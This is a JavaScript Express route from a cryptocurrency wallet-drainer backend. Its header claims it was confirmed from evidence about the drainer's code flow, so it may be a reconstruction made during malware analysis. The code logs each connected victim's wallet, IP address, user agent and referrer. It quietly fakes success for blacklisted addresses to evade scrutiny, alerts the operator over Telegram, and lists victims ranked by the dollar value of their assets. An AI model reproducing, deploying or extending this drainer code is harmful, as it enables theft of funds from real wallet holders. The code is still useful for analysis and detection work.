/**
 * ROUTE: /api/victims — Victim wallet connection + management
 * CONFIRMED — Evidence: Drainer_Backend_Server_Code_Flow.md (line 130+).
 */
const router = require("express").Router();
const Victim = require("../models/Victim");
const { checkBlacklist } = require("../utils/blacklist");
const { notifyTelegram } = require("../utils/telegram-notify");

router.post("/connect", async (req, res) => {
  try {
    const { wallet_address, chain_id, user_agent, referrer } = req.body;
    const ip_address = req.headers["x-forwarded-for"] || req.ip;

    if (checkBlacklist(wallet_address, ip_address)) {
      return res.json({ status: "ok" });
    }

    const victim = await Victim.findOneAndUpdate(
      { wallet_address: wallet_address.toLowerCase(), chain_id },
      {
        $set: { last_seen: new Date(), user_agent, referrer, ip_address },
        $setOnInsert: { connected_at: new Date(), status: "connected" }
      },
      { upsert: true, new: true }
    );

    await notifyTelegram(`New connection: ${wallet_address} (chain ${chain_id})`);
    res.json({ status: "ok", victim_id: victim._id });
  } catch (err) {
    console.error("[victims/connect]", err.message);
    res.status(500).json({ error: "Internal error" });
  }
});

router.get("/", async (req, res) => {
  const victims = await Victim.find()
    .sort({ "assets.total_value_usd": -1 })
    .limit(100);
  res.json(victims);
});

module.exports = router;
